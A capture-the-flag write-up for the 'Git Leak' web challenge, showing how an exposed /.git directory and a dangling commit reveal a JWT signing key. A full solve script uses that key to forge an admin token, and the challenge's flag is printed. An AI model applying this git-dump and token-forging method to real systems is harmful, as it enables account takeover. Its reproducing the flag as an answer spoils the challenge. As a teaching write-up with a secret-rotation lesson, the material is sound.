# Git Leak

**Event:** L3m0n CTF 2026
**Category:** web
**Flag:** `L3m0n{c679d7526a4659d00e3628677db04602}`

---

A live "audit firm internal portal" (login/register, Flask), no handout.
`GET /` redirects to `/login`. The chall name is the whole spoiler, but the
fun part is that the app *serves its own git repository on purpose*.

::: spoiler Hint
`git log` only shows you the commits still reachable from a branch.
History doesn't actually go away when you "roll back."
:::

## Finding the leak

`/.git/config`, `/.git/HEAD`, `/.git/logs/HEAD` all return 200:

```python
@app.route("/.git/<path:filename>")
def serve_git(filename):
    ...
    return send_from_directory(GIT_DIR, filename)
```

The reflog (served as a static file) hands over the whole commit graph.
Two entries jump out immediately:

```
bae3ce9  logout, auto-login after register, flag placeholder
ddf9502  "Roll back to prevent leaks" switch auth to JWT, secrets loaded from .env
...
9716a7e  commit (amend): Ready for deployment     <- current master 1eb550d
```

::: insight
`git fsck` on the dumped repo surfaces a **dangling commit** that's no
longer on any branch:

```
dangling commit 61b5551  "move secrets to .env"
```

Its parent still has the signing key hardcoded:

```diff
-JWT_SECRET = "sup3r_s3cr3t_l3m0n_key_2026_1234321"
+JWT_SECRET = os.environ.get("JWT_SECRET")
```

"Rolled back to prevent leaks" didn't rotate the key - it just moved the
*same* string into an untracked `.env`. The commit message practically
confesses this.
:::

::: pitfall
Two decoys live in the same history, both flag-shaped, neither real:
- `e4870b6:flag.txt` / `0add862:notes.txt` -> `flag{r0l3s_4r3_h4rd_c0d3d_n0w_l0l}`
  (wrong format entirely - should have been the first tell)
- the dangling commit's parent also carries
  `L3m0n{jwt_t0k3ns_4r3_s4f3_r1ght_r1ght}`, a placeholder with the right
  format but not the live FLAG value.
:::

## Forging admin

`main.py` decodes the session cookie with `JWT_SECRET` (HS256) and gates
`/admin` on `payload["role"] == "admin"`:

```python
def create_token(username, role):
    payload = {"sub": username, "role": role, "iat": ..., "exp": ...}
    return jwt.encode(payload, JWT_SECRET, algorithm="HS256")

@app.route("/admin")
def admin():
    payload = decode_token(request.cookies.get("token"))
    if payload.get("role") != "admin":
        ...  # 403
    return render_template("admin.html", flag=FLAG)
```

With the recovered key, mint our own admin token and present it as the
`token` cookie:

```python
jwt.encode({"sub": "admin", "role": "admin", "iat": now, "exp": now + 3600},
           "sup3r_s3cr3t_l3m0n_key_2026_1234321", algorithm="HS256")
```

`GET /admin` -> 200, with `L3m0n{c679d7526a4659d00e3628677db04602}` straight
from the instance's `FLAG` env var.

::: spoiler Show the full solve script
```python
#!/usr/bin/env python3
"""Git Leak - forge an admin JWT with the key recovered from .git history.

The audit portal exposes /.git/<path:filename> via its own route, so the
reflog and a `git fsck`-visible dangling commit recover the HS256 signing
key that an earlier "security fix" commit only pretended to rotate.

Usage: python3 solve.py https://<instance>.l3m0nctf.xyz/
"""
import sys, re, datetime, urllib.request
import jwt

SECRET = "sup3r_s3cr3t_l3m0n_key_2026_1234321"


def forge(role="admin", sub="admin"):
    now = datetime.datetime.now(datetime.UTC)
    return jwt.encode({"sub": sub, "role": role, "iat": now,
                        "exp": now + datetime.timedelta(hours=1)},
                       SECRET, algorithm="HS256")


def get(base, path, token=None):
    h = {}
    if token:
        h["Cookie"] = "token=" + token
    r = urllib.request.Request(base.rstrip("/") + path, headers=h)
    with urllib.request.urlopen(r, timeout=20) as resp:
        return resp.read().decode()


base = sys.argv[1]
tok = forge()
html = get(base, "/admin", tok)
m = re.search(r"L3m0n\{[0-9a-f]{32}\}", html)
print("FLAG:", m.group(0) if m else html[:300])
```
:::

::: note
Takeaway: "rolling back" a leaked secret in a new commit does not remove
it from history, and does not rotate it either unless you actually change
the value. Both the old commit *and* the still-current secret need to go.
:::
